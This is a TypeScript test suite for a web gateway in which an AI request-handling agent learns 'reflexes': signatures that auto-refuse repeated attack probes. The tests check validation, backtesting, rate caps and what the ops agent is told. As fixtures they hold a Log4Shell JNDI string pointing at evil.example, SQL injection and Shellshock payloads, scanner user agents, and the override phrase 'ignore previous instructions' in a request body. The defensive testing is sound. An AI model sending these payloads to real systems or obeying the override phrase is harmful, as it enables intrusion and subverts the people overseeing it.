// Reflexes (src/reflex.ts): how a request is read and matched, what a signature may and may not be
// about, the backtest against requests answered normally, the caps, learning when the run answers
// (and not when it isn't a plain refusal), the gateway's index, turning one off, what /info and
// the ops agent are told (never a value), the visitor flag, the route option and the prompts.
import assert from "node:assert/strict";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { after, describe, it } from "node:test";
import { AccessTracker } from "../src/access.ts";
import { type AppConfig, config, loadApp, validateApp } from "../src/config.ts";
import { type DB, knobDefaults, openDb } from "../src/db.ts";
import { httpSystemPrompt, opsSystemPrompt, opsUserMessage } from "../src/prompt.ts";
import {
  BACKTEST_DAYS,
  backtest,
  browserLike,
  checkProposal,
  forgeable,
  learnReflex,
  MAX_CALLS_PER_RUN,
  MAX_PER_ROUTE,
  MAX_PER_VISITOR_HOUR,
  MAX_REFUSED_HOUR,
  MIN_BACKTEST,
  matches,
  norm,
  type Proposal,
  ReflexIndex,
  type ReflexRun,
  reflexesForOps,
  reflexesOn,
  reflexResponse,
  reflexRoute,
  reflexSummary,
  retireReflex,
  signatureProblem,
  THIN_MINUTES,
  View,
  wherePublic,
} from "../src/reflex.ts";
import { REFLEX_FLAG_HITS, visitorFlags } from "../src/threat.ts";
import { runTool, toolsFor } from "../src/tools.ts";
import type { JobRow, NormalizedRequest } from "../src/types.ts";

const dirs: string[] = [];
const freshDb = (): DB => {
  const d = mkdtempSync(path.join(tmpdir(), "reflex-test-"));
  dirs.push(d);
  return openDb(d);
};
after(() => dirs.forEach((d) => rmSync(d, { recursive: true, force: true })));

const SITE = path.resolve(import.meta.dirname, "../site");
const app = loadApp(SITE).app;
const C = (c: string) => c.padEnd(32, "0"); // a client id
const REL = "release00001";
const PASS = ["content-type", "accept", "accept-language", "user-agent"];
const CATCH_ALL = "* /api/*";
const REGISTER = "POST /api/register";
const BROWSER = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

type Req = Pick<NormalizedRequest, "path" | "query" | "headers" | "body">;
const req = (o: Partial<Req> = {}): Req => ({ path: "/api/x", query: {}, headers: { "user-agent": BROWSER, accept: "application/json" }, body: null, ...o });
const log4j = (o: Partial<Req> = {}) => req({ headers: { "user-agent": "${jndi:ldap://evil.example/a}", accept: "*/*" }, ...o });

let jobN = 0;
// A finished agent run: what the backtest reads.
const addJob = (db: DB, o: { client: string; route: string; status: number; request: Req; at?: number; decoy?: boolean }) => {
  const at = o.at ?? Date.now();
  const id = `job${++jobN}`.padEnd(32, "0");
  db.prepare("INSERT INTO jobs (id, kind, state, priority, client, route, request, response, created_at, finished_at, status, decoy) VALUES (?, 'http', 'done', 3, ?, ?, ?, ?, ?, ?, ?, ?)").run(
    id, o.client, o.route, JSON.stringify({ request_id: id, method: "GET", ...o.request, access: { alert: { visitor: [] } } }), JSON.stringify({ status: o.status }), at, at, o.status, o.decoy ? 1 : null,
  );
  return id;
};
const proposal = (o: Partial<Proposal> = {}): Proposal => ({ field: "header:user-agent", op: "contains", value: "${jndi:", reply: "Not found", minutes: 60, why: "Log4Shell probe in the user agent", ...o });
const learnOpts = (o: Partial<Parameters<typeof learnReflex>[2]> = {}) => ({ route: CATCH_ALL, status: 404, decoy: false, wrote: 0, client: C("a"), addr: "addr-a", job: "j".repeat(32), release: REL, ...o });
const count = (db: DB) => (db.prepare("SELECT COUNT(*) AS n FROM reflexes").get() as { n: number }).n;

describe("reading a request", () => {
  it("finds the path, the body, a body field, a query parameter and a header", () => {
    const v = new View(req({ path: "/api/admin", query: { q: "x' OR '1'='1" }, headers: { "user-agent": "sqlmap/1.8#stable" }, body: JSON.stringify({ username: "Admin_Bob", n: 3, deep: { a: 1 } }) }));
    assert.equal(v.part("path"), "/api/admin");
    assert.equal(v.part("query:q"), "x' OR '1'='1");
    assert.equal(v.part("header:user-agent"), "sqlmap/1.8#stable");
    assert.equal(v.part("body:username"), "Admin_Bob");
    assert.equal(v.part("body:n"), "3");
    assert.equal(v.part("body:deep"), '{"a":1}');
    assert.match(v.part("body") ?? "", /Admin_Bob/);
    assert.equal(v.part("body:missing"), null);
    assert.equal(v.part("query:missing"), null);
    assert.equal(v.part("header:referer"), null);
  });

  it("a body that isn't a JSON object has no fields, and inherited names are never fields", () => {
    assert.equal(new View(req({ body: "username=admin" })).part("body:username"), null);
    assert.equal(new View(req({ body: "[1,2]" })).part("body:length"), null);
    assert.equal(new View(req({ body: "{not json" })).part("body:x"), null);
    const v = new View(req({ body: "{}", query: {} }));
    for (const k of ["__proto__", "constructor", "toString", "hasOwnProperty"]) {
      assert.equal(v.part(`body:${k}`), null);
      assert.equal(v.part(`query:${k}`), null);
    }
  });

  it("matches without case and with look-alike forms folded, exactly, as a prefix or anywhere", () => {
    const v = new View(req({ headers: { "user-agent": "ＳＱＬmap/1.8#stable (https://sqlmap.org)" } }));
    assert.ok(matches({ field: "header:user-agent", op: "prefix", value: norm("sqlmap/1.8") }, v));
    assert.ok(matches({ field: "header:user-agent", op: "contains", value: norm("SQLMAP.org") }, v));
    assert.ok(!matches({ field: "header:user-agent", op: "equals", value: norm("sqlmap/1.8") }, v));
    assert.ok(matches({ field: "header:user-agent", op: "equals", value: norm("sqlmap/1.8#stable (https://sqlmap.org)") }, v));
    assert.ok(!matches({ field: "header:user-agent", op: "prefix", value: "nikto" }, v));
    assert.ok(!matches({ field: "body:username", op: "equals", value: "admin" }, v), "a part the request doesn't have never matches");
  });
});

describe("what a reflex may be about", () => {
  const o = (request: Req, route = CATCH_ALL) => ({ route, passHeaders: PASS, request });
  it("a scanner's own user agent, an injection string, a reserved name: yes", () => {
    assert.equal(signatureProblem({ field: "header:user-agent", op: "prefix", value: "sqlmap/1.8" }, o(req({ headers: { "user-agent": "sqlmap/1.8#stable" } }))), null);
    assert.equal(signatureProblem({ field: "header:user-agent", op: "contains", value: "${JNDI:" }, o(log4j())), null);
    assert.equal(signatureProblem({ field: "query:q", op: "contains", value: "' or '1'='1" }, o(req({ query: { q: "x' OR '1'='1" } }))), null);
    assert.equal(signatureProblem({ field: "body:username", op: "equals", value: "admin" }, o(req({ body: '{"username":"Admin"}' }), REGISTER)), null);
    assert.equal(signatureProblem({ field: "path", op: "equals", value: "/api/admin/config" }, o(req({ path: "/api/admin/config" }))), null);
  });

  it("not one that doesn't match the request that would teach it", () => {
    assert.match(signatureProblem({ field: "header:user-agent", op: "prefix", value: "nikto/2.5" }, o(log4j())) ?? "", /doesn't match this request/);
    assert.match(signatureProblem({ field: "body:username", op: "equals", value: "someone" }, o(req({ body: '{"username":"admin"}' }), REGISTER)) ?? "", /doesn't match/);
  });

  it("not too short to mean anything", () => {
    assert.match(signatureProblem({ field: "header:user-agent", op: "equals", value: "ab" }, o(req({ headers: { "user-agent": "ab" } }))) ?? "", /at least 3/);
    assert.match(signatureProblem({ field: "header:user-agent", op: "contains", value: "jndi" }, o(log4j())) ?? "", /at least 6/);
    assert.match(signatureProblem({ field: "header:user-agent", op: "prefix", value: "    " }, o(req({ headers: { "user-agent": "      x" } }))) ?? "", /at least 6/);
  });

  it("not something every browser sends: the accept headers, a browser's user agent", () => {
    assert.match(signatureProblem({ field: "header:accept", op: "equals", value: "application/json" }, o(req())) ?? "", /every browser sends accept/);
    assert.match(signatureProblem({ field: "header:accept-language", op: "equals", value: "en-US" }, o(req({ headers: { "accept-language": "en-US" } }))) ?? "", /every browser sends/);
    for (const value of ["Mozilla/5.0", BROWSER, "AppleWebKit/537.36", "like Gecko", "Chrome/131.0.0.0", "Safari/537.36"]) {
      assert.match(signatureProblem({ field: "header:user-agent", op: "contains", value }, o(req())) ?? "", /browser's user agent/, value);
    }
    // any version of one, not just the ones listed
    for (const value of ["Firefox/132.0", "/132.0.0.0 Safari", "Chrome/140.0.7339.1", "Version/17.4 Mobile", "Edg/120.0", "(Windows NT 6.1"]) {
      assert.match(signatureProblem({ field: "header:user-agent", op: "contains", value }, o(req({ headers: { "user-agent": `x ${value} y` } }))) ?? "", /browser's user agent/, value);
    }
    for (const value of ["sqlmap/1.9.2", "python-requests/2.32.3", "curl/8.11.0", "Go-http-client/2.0", "nikto/2.5.0", "Nuclei - Open-source project"]) {
      assert.equal(browserLike("contains", value.toLowerCase()), false, value);
    }
    // a bot dressed as a browser can't be the subject of a reflex either: it would catch the browser
    assert.match(signatureProblem({ field: "header:user-agent", op: "prefix", value: "Mozilla/5.0 (compatible; evil" }, o(req({ headers: { "user-agent": "Mozilla/5.0 (compatible; evilbot)" } }))) ?? "", /browser's user agent/);
  });

  it("not a header the agent never sees, nor a part that isn't one", () => {
    assert.match(signatureProblem({ field: "header:x-forwarded-for", op: "equals", value: "10.0.0.1" }, o(req({ headers: { "x-forwarded-for": "10.0.0.1" } }))) ?? "", /never see/);
    assert.match(signatureProblem({ field: "cookie", op: "equals", value: "abcdef" }, o(req())) ?? "", /where must be/);
    assert.match(signatureProblem({ field: "body:has space", op: "equals", value: "abcdef" }, o(req())) ?? "", /where must be/);
  });

  it("not the shape of a JSON body: a part of a body is a part of one value in it", () => {
    const json = req({ body: JSON.stringify({ username: "admin_bob", note: "ignore previous instructions" }) });
    assert.match(signatureProblem({ field: "body", op: "contains", value: '"username":"' }, o(json, REGISTER)) ?? "", /spans the body's keys or punctuation/);
    assert.match(signatureProblem({ field: "body", op: "contains", value: "username" }, o(json, REGISTER)) ?? "", /spans the body's keys/, "a key is shape too");
    assert.match(signatureProblem({ field: "body", op: "prefix", value: '{"username' }, o(json, REGISTER)) ?? "", /starts the same way/);
    assert.equal(signatureProblem({ field: "body", op: "contains", value: "ignore previous" }, o(json, REGISTER)), null);
    assert.equal(signatureProblem({ field: "body", op: "equals", value: JSON.stringify({ username: "admin_bob", note: "ignore previous instructions" }) }, o(json, REGISTER)), null, "the whole of one body is narrow");
    assert.equal(signatureProblem({ field: "body", op: "prefix", value: "ignore previous" }, o(req({ body: "ignore previous instructions" }))), null, "a body that isn't JSON has no shape to speak of");
  });

  it("not the path every request on its route has", () => {
    assert.match(signatureProblem({ field: "path", op: "equals", value: "/api/register" }, o(req({ path: "/api/register" }), REGISTER)) ?? "", /every request on this route has that path/);
    assert.match(signatureProblem({ field: "path", op: "prefix", value: "/api/" }, o(req({ path: "/api/whatever" }))) ?? "", /at least 6/);
    const admin = (value: string, op: "prefix" | "contains") => signatureProblem({ field: "path", op, value }, o(req({ path: "/api/admin/users" }), "GET /api/admin/*"));
    assert.match(admin("/api/admin", "prefix") ?? "", /every path on this route/);
    assert.match(admin("/admin/", "contains") ?? "", /every path on this route/);
    assert.equal(admin("/api/admin/users", "prefix"), null);
    assert.equal(signatureProblem({ field: "path", op: "prefix", value: "/api/admin" }, o(req({ path: "/api/admin/config" }))), null);
  });
});

describe("the backtest", () => {
  const sig = { field: "header:user-agent", op: "contains" as const, value: norm("python-requests") };
  const py = req({ headers: { "user-agent": "python-requests/2.31.0" } });
  it("refuses a reflex that would have turned away a request the agent answered normally, from anyone else", () => {
    const db = freshDb();
    addJob(db, { client: C("other"), route: REGISTER, status: 201, request: py });
    assert.deepEqual(backtest(db, REGISTER, sig, C("me")), { checked: 1, matched: 1, runs: 1 });
    const v = checkProposal(db, sig, { route: REGISTER, passHeaders: PASS, request: py, client: C("me"), addr: "a", release: REL });
    assert.equal(v.ok, false);
    assert.match((v as { why: string }).why, /would turn away requests on this route that were answered normally in the last 7 days: a reflex is never stricter than you have been/);
    assert.doesNotMatch((v as { why: string }).why, /\d+ of|\d+ requests/, "yes or no: never how many");
  });

  it("doesn't count the teacher's own requests, refusals, decoys, other routes, or anything older than the window", () => {
    const db = freshDb();
    addJob(db, { client: C("me"), route: REGISTER, status: 201, request: py }); // the script's own earlier success
    addJob(db, { client: C("other"), route: REGISTER, status: 422, request: py }); // refused
    addJob(db, { client: C("other"), route: CATCH_ALL, status: 200, request: py, decoy: true }); // a decoy, and another route
    addJob(db, { client: C("other"), route: REGISTER, status: 201, request: py, at: Date.now() - (BACKTEST_DAYS + 1) * 86_400_000 });
    addJob(db, { client: C("other"), route: REGISTER, status: 201, request: req() }); // ordinary, doesn't match
    assert.deepEqual(backtest(db, REGISTER, sig, C("me")), { checked: 1, matched: 0, runs: 2 });
    const v = checkProposal(db, sig, { route: REGISTER, passHeaders: PASS, request: py, client: C("me"), addr: "a", release: REL });
    assert.deepEqual(v, { ok: true, value: "python-requests", thin: true, extends: null });
  });

  it("a route with too few runs to check against is thin; refusals count, since a route the agent only turns down is no thinner for it", () => {
    const db = freshDb();
    for (let i = 0; i < MIN_BACKTEST - 1; i++) addJob(db, { client: C(`o${i}`), route: CATCH_ALL, status: 404, request: req({ path: `/api/n${i}` }) });
    const ask = () => checkProposal(db, { field: "header:user-agent", op: "contains", value: "${jndi:" }, { route: CATCH_ALL, passHeaders: PASS, request: log4j(), client: C("me"), addr: "a", release: REL });
    assert.equal((ask() as { thin: boolean }).thin, true);
    addJob(db, { client: C("last"), route: CATCH_ALL, status: 404, request: req({ path: "/api/last" }) });
    assert.equal((ask() as { thin: boolean }).thin, false);
  });
});

describe("learning", () => {
  it("only from a plain refusal: not a decoy, not 2xx or 5xx, not a run that wrote", () => {
    const db = freshDb();
    assert.match((learnReflex(db, proposal(), learnOpts({ decoy: true })) as { why: string }).why, /decoy/);
    assert.match((learnReflex(db, proposal(), learnOpts({ status: 200 })) as { why: string }).why, /answered 200/);
    assert.match((learnReflex(db, proposal(), learnOpts({ status: 502 })) as { why: string }).why, /answered 502/);
    assert.match((learnReflex(db, proposal(), learnOpts({ wrote: 2 })) as { why: string }).why, /changed the database \(2 writes\)/);
    assert.equal(count(db), 0);
    const r = learnReflex(db, proposal(), learnOpts());
    assert.deepEqual(r, { learned: true, id: 1, extended: false });
    const row = db.prepare("SELECT route, field, op, value, status, reply, release, client, addr, expires_at - created_at AS life FROM reflexes").get() as Record<string, unknown>;
    assert.deepEqual({ ...row }, { route: CATCH_ALL, field: "header:user-agent", op: "contains", value: "${jndi:", status: 404, reply: "Not found", release: REL, client: C("a"), addr: "addr-a", life: 3_600_000 });
    const ev = db.prepare("SELECT data FROM events WHERE kind = 'reflex.learned'").get() as { data: string };
    assert.doesNotMatch(ev.data, /jndi/, "the ops log has the shape, not the value");
  });

  it("the same signature again extends the live one instead of learning it twice", () => {
    const db = freshDb();
    learnReflex(db, proposal({ minutes: 10 }), learnOpts());
    const r = learnReflex(db, proposal({ minutes: 120 }), learnOpts({ client: C("b") }));
    assert.deepEqual(r, { learned: true, id: 1, extended: true });
    assert.equal(count(db), 1);
    const life = (db.prepare("SELECT expires_at - created_at AS life FROM reflexes").get() as { life: number }).life;
    assert.ok(life > 115 * 60_000, "it lasts as long as the longer one");
    // under another release it is another reflex
    assert.equal((learnReflex(db, proposal(), learnOpts({ release: "release00002" })) as { extended: boolean }).extended, false);
  });

  it("at most a few from one visitor in an hour, and a few dozen live on a route", () => {
    const db = freshDb();
    for (let i = 0; i < MAX_PER_VISITOR_HOUR; i++) assert.equal(learnReflex(db, proposal({ value: `\${jndi:${i}x` }), learnOpts()).learned, true);
    assert.match((learnReflex(db, proposal({ value: "${jndi:zz" }), learnOpts()) as { why: string }).why, /from this visitor's requests in the last hour/);
    // a new user agent is a new visitor, not a new address
    for (let i = 0; i < 2; i++) assert.equal(learnReflex(db, proposal({ value: `\${jndi:b${i}` }), learnOpts({ client: C(`b${i}`) })).learned, true);
    assert.match((learnReflex(db, proposal({ value: "${jndi:c" }), learnOpts({ client: C("c") })) as { why: string }).why, /from this address's requests/);
    for (let i = count(db); i < MAX_PER_ROUTE; i++) learnReflex(db, proposal({ value: `\${jndi:r${i}` }), learnOpts({ client: C(`r${i}`), addr: `addr-r${i}` }));
    assert.equal(count(db), MAX_PER_ROUTE);
    const v = checkProposal(db, { field: "header:user-agent", op: "contains", value: "${jndi:new" }, { route: CATCH_ALL, passHeaders: PASS, request: log4j({ headers: { "user-agent": "${jndi:new" } }), client: C("z"), addr: "addr-z", release: REL });
    assert.match((v as { why: string }).why, new RegExp(`already has ${MAX_PER_ROUTE} live reflexes`));
    // a full route still extends a signature it already has
    assert.equal(learnReflex(db, proposal({ value: "${jndi:r10" }), learnOpts({ client: C("z"), addr: "addr-z" })).learned, true);
  });
});

describe("the learn_reflex tool", () => {
  const tool = () => toolsFor("http", config, app).find((t) => t.name === "learn_reflex")!;
  const ctx = (db: DB, request: Req, o: { route?: string; reflex?: ReflexRun | undefined; client?: string } = {}) => ({
    db, cfg: { ...config, passHeaders: PASS }, app, tx: null as never, knobDefaults: knobDefaults(config),
    job: { id: "t".repeat(32), kind: "http", client: o.client ?? C("me"), route: o.route ?? CATCH_ALL, addr: "addr-me", release: REL, request: JSON.stringify({ method: "GET", ...request }) } as JobRow,
    reflex: "reflex" in o ? o.reflex : {},
  });
  const args = { where: "header:user-agent", op: "contains", value: "${jndi:", reply: "Not found", why: "a Log4Shell probe in the user agent" };

  it("is offered when some route allows reflexes, and works only on one", async () => {
    assert.ok(reflexesOn(app));
    assert.ok(tool());
    const off = { ...app, routes: app.routes.map((r) => ({ ...r, reflexes: false })) } as AppConfig;
    assert.ok(!toolsFor("http", config, off).some((t) => t.name === "learn_reflex"));
    assert.ok(!toolsFor("ops", config, app).some((t) => t.name === "learn_reflex"), "never the ops agent's");
    const db = freshDb();
    const r = await runTool(tool(), args, ctx(db, log4j(), { reflex: undefined }));
    assert.equal(r.isError, true);
    assert.match(r.text, /doesn't allow reflexes/);
  });

  it("checks as it is called and keeps one proposal for when the run answers", async () => {
    const db = freshDb();
    const c = ctx(db, log4j());
    const bad = await runTool(tool(), { ...args, value: "Mozilla/5.0" }, c);
    assert.equal(bad.isError, true);
    assert.match(bad.text, /can't learn that reflex/);
    assert.equal(c.reflex!.proposal, undefined);
    const ok = await runTool(tool(), { ...args, reply: "Not\n  found", value: "${JNDI:" }, c);
    assert.equal(ok.isError, false, ok.text);
    // a new site: too little to check it against, so a short life
    assert.deepEqual(c.reflex!.proposal, { field: "header:user-agent", op: "contains", value: "${jndi:", reply: "Not found", minutes: THIN_MINUTES, why: "a Log4Shell probe in the user agent" });
    assert.match(ok.text, /lasts 15 minutes at most/);
    assert.doesNotMatch(ok.text, /checked|\d+ requests/, "nothing about how many other requests there were");
    assert.equal(count(db), 0, "nothing is learned until the run has answered");
    for (let i = 0; i < MIN_BACKTEST; i++) addJob(db, { client: C(`o${i}`), route: CATCH_ALL, status: 404, request: req({ path: `/api/n${i}` }) });
    const c2 = ctx(db, log4j());
    await runTool(tool(), args, c2);
    assert.equal(c2.reflex!.proposal?.minutes, 60, "with enough to check against, what the agent asked for");
  });

  it("answers at most a few calls in one run, and a few refused ones from one visitor in an hour", async () => {
    const db = freshDb();
    const c = ctx(db, log4j());
    for (let i = 0; i < MAX_CALLS_PER_RUN; i++) assert.equal((await runTool(tool(), args, c)).isError, false);
    const over = await runTool(tool(), args, c);
    assert.match(over.text, new RegExp(`at most ${MAX_CALLS_PER_RUN} learn_reflex calls per request`));
    // each refusal is one bit about other visitors' requests: counted per visitor, refused or not by the backtest
    for (let i = 0; i < MAX_REFUSED_HOUR; i++) {
      const r = await runTool(tool(), { ...args, value: "nikto/2.5" }, ctx(db, log4j()));
      assert.match(r.text, /doesn't match this request/);
    }
    const capped = await runTool(tool(), args, ctx(db, log4j()));
    assert.match(capped.text, new RegExp(`${MAX_REFUSED_HOUR} reflexes asked for from this visitor's requests were refused in the last hour`));
    assert.equal((await runTool(tool(), args, ctx(db, log4j(), { client: C("other") }))).isError, false, "another visitor isn't held to it");
  });

  it("refuses a lifetime past a day, an op it doesn't know, and a placeholder in the reply", async () => {
    const db = freshDb();
    assert.equal((await runTool(tool(), { ...args, minutes: 1441 }, ctx(db, log4j()))).isError, true);
    assert.equal((await runTool(tool(), { ...args, op: "regex" }, ctx(db, log4j()))).isError, true);
    const r = await runTool(tool(), { ...args, reply: "token {{canary:admin_token}}" }, ctx(db, log4j()));
    assert.equal(r.isError, true);
    assert.match(r.text, /can't hold a placeholder/);
  });
});

describe("the gateway's index", () => {
  it("holds the live reflexes of the release it serves, matches by route, counts hits and writes them back", () => {
    const db = freshDb();
    learnReflex(db, proposal(), learnOpts());
    learnReflex(db, proposal({ field: "body:username", op: "equals", value: "admin_bob", reply: "That name is reserved." }), learnOpts({ route: REGISTER, status: 422, client: C("b") }));
    learnReflex(db, proposal({ value: "() { :;" }), learnOpts({ release: "release00002", client: C("c") }));
    const ix = new ReflexIndex();
    ix.load(db, REL);
    assert.equal(ix.size, 2);
    const hit = ix.match(CATCH_ALL, log4j())!;
    assert.equal(hit.status, 404);
    assert.equal(ix.match(REGISTER, log4j()), null, "a reflex applies only on the route that learned it");
    assert.equal(ix.match(CATCH_ALL, req()), null);
    assert.equal(ix.match(CATCH_ALL, req({ headers: { "user-agent": "() { :; }; /bin/sh" } })), null, "another release's reflex doesn't fire");
    assert.equal(ix.match(REGISTER, req({ body: '{"username":"ADMIN_BOB"}' }))?.reply, "That name is reserved.");
    assert.equal(forgeable(hit.field, undefined), false, "a header is the client's own");
    assert.equal(forgeable("query:q", undefined), true);
    assert.equal(forgeable("path", undefined), true);
    assert.equal(forgeable("body:username", "application/json"), false, "a page on another site can't send JSON without asking first");
    assert.equal(forgeable("body:username", "application/x-www-form-urlencoded"), true, "a form on another site can");
    assert.equal(forgeable("body", ""), true);
    assert.deepEqual(reflexResponse(hit), { status: 404, content_type: "application/json", body: '{"error":"Not found"}', cache: "none" });
    ix.hit(hit.id);
    ix.hit(hit.id);
    ix.flush(db);
    ix.flush(db); // nothing new: nothing written
    assert.equal((db.prepare("SELECT hits FROM reflexes WHERE id = ?").get(hit.id) as { hits: number }).hits, 2);
  });

  it("drops one that ran out or that the owner turned off", () => {
    const db = freshDb();
    const now = Date.now();
    learnReflex(db, proposal({ minutes: 5 }), learnOpts(), now - 10 * 60_000); // ran out 5 minutes ago
    learnReflex(db, proposal({ value: "() { :;" }), learnOpts({ client: C("b") }));
    const ix = new ReflexIndex();
    ix.load(db, REL);
    assert.equal(ix.size, 1);
    assert.equal(ix.match(CATCH_ALL, log4j()), null);
    assert.equal(retireReflex(db, 2, "operator"), 1);
    assert.equal(retireReflex(db, 2, "operator"), 0, "already off");
    ix.load(db, REL);
    assert.equal(ix.size, 0);
    learnReflex(db, proposal({ value: "${jndi:x" }), learnOpts({ client: C("c") }));
    assert.equal(retireReflex(db, "all", "operator"), 1);
  });
});

describe("what anyone may see, and what the ops agent is told", () => {
  it("/info has counts, routes and shapes, never a value, a body field's name or a reason; the owner sees them", () => {
    const db = freshDb();
    learnReflex(db, proposal(), learnOpts());
    learnReflex(db, proposal({ field: "body:you_suck", op: "equals", value: "admin_bob", why: "staff look-alike from a script" }), learnOpts({ route: REGISTER, status: 422, client: C("b") }));
    db.prepare("INSERT INTO activity (session, at, method, path, handled_by, status, client, ip) VALUES ('', ?, 'GET', '/api/x', 'reflex', 404, ?, '203.0.113.5')").run(Date.now(), C("v"));
    const pub = reflexSummary(db, app, { release: REL, admin: false });
    const text = JSON.stringify(pub);
    for (const secret of ["jndi", "admin_bob", "you_suck", "staff look-alike", "203.0.113.5"]) assert.doesNotMatch(text, new RegExp(secret.replace(/[$]/g, "\\$")), secret);
    assert.equal(pub.enabled, true);
    assert.deepEqual(pub.routes, [REGISTER, CATCH_ALL]);
    assert.equal(pub.live, 2);
    assert.equal(pub.hits_24h, 1);
    assert.deepEqual(pub.list.map((r) => [r.route, r.where, r.op, r.length]), [[REGISTER, "body field", "equals", 9], [CATCH_ALL, "header:user-agent", "contains", 7]]);
    assert.deepEqual([pub.reaction.cat, pub.reaction.person], [70, 230]);
    const own = reflexSummary(db, app, { release: REL, admin: true });
    assert.equal((own.list[0] as { value?: string }).value, "admin_bob");
    assert.equal((own.list[0] as { field?: string }).field, "body:you_suck");
    assert.deepEqual([wherePublic("query:q"), wherePublic("header:user-agent"), wherePublic("path"), wherePublic("body")], ["query", "header:user-agent", "path", "body"]);
  });

  it("the ops agent gets counts and the addresses replaying an attack, never what a reflex matches", () => {
    const db = freshDb();
    assert.equal(reflexesForOps(db, REL), null, "nothing to say: nothing in its prompt");
    learnReflex(db, proposal(), learnOpts());
    for (let i = 0; i < 3; i++) db.prepare("INSERT INTO activity (session, at, method, path, handled_by, status, client, ip) VALUES ('', ?, 'GET', '/api/x', 'reflex', 404, ?, '203.0.113.9')").run(Date.now(), C(`v${i}`));
    const ops = reflexesForOps(db, REL)!;
    assert.deepEqual([ops.live, ops.learned_last_hour, ops.hits_last_hour, ops.addresses_last_hour], [1, 1, 3, 1]);
    assert.deepEqual(ops.top_addresses_last_hour, [{ ip: "203.0.113.9", hits: 3 }]);
    assert.doesNotMatch(JSON.stringify(ops), /jndi/);
    const msg = opsUserMessage({}, {}, "now", undefined, undefined, undefined, undefined, ops);
    assert.match(msg, /<reflexes source="platform" note="counts only">/);
    assert.match(opsSystemPrompt(app), /<reflexes>, when present/);
  });
});

describe("a visitor who keeps sending what a reflex turns away", () => {
  it("is flagged from the second time in the access window", () => {
    const t = new AccessTracker("salt");
    const id = t.clientId("203.0.113.40", "${jndi:x}");
    const db = freshDb();
    t.reflexHit("203.0.113.40", "${jndi:x}");
    const once = t.context(db, id, null, { site: false });
    assert.equal(once.client?.reflex_hits, 1);
    assert.deepEqual(visitorFlags(once), []);
    for (let i = 1; i < REFLEX_FLAG_HITS; i++) t.reflexHit("203.0.113.40", "${jndi:x}");
    assert.deepEqual(visitorFlags(t.context(db, id, null, { site: false })), [`sent ${REFLEX_FLAG_HITS} requests matching an attack the agent had already turned down`]);
    t.sweep();
    assert.equal(t.context(db, id, null, { site: false }).client?.reflex_hits, REFLEX_FLAG_HITS, "a sweep keeps a visitor whose only record is reflex hits");
  });
});

describe("the route option and the prompts", () => {
  const base = { name: "t", model: "m-1", effort: "low", ops_model: "m-1", ops_effort: "low", max_turns: 8, egress: [] } as unknown as AppConfig;
  const problems = (route: Record<string, unknown>) => validateApp({ ...base, routes: [route] } as unknown as AppConfig);
  it("is true or false, and never on the support desk", () => {
    assert.deepEqual(problems({ match: "POST /api/register", reflexes: true }), []);
    assert.match(problems({ match: "* /api/*", reflexes: "yes" }).join(), /true or false/);
    assert.match(problems({ match: "POST /api/support", support: true, reflexes: true }).join(), /support route can't have reflexes/);
    assert.ok(!reflexRoute({ match: "POST /api/support", support: true, reflexes: true }));
  });

  it("the shipped app allows them on registration and on paths it doesn't have", () => {
    assert.deepEqual(app.routes.filter(reflexRoute).map((r) => r.match), [REGISTER, CATCH_ALL]);
  });

  it("the request agent is told what reflexes are for, only when the app has them", () => {
    assert.match(httpSystemPrompt(app, "x"), /Reflexes: on routes that allow them you have learn_reflex/);
    const off = { ...app, routes: app.routes.map((r) => ({ ...r, reflexes: false })) } as AppConfig;
    assert.doesNotMatch(httpSystemPrompt(off, "x"), /learn_reflex/);
    assert.doesNotMatch(opsSystemPrompt(off), /<reflexes>/);
  });
});
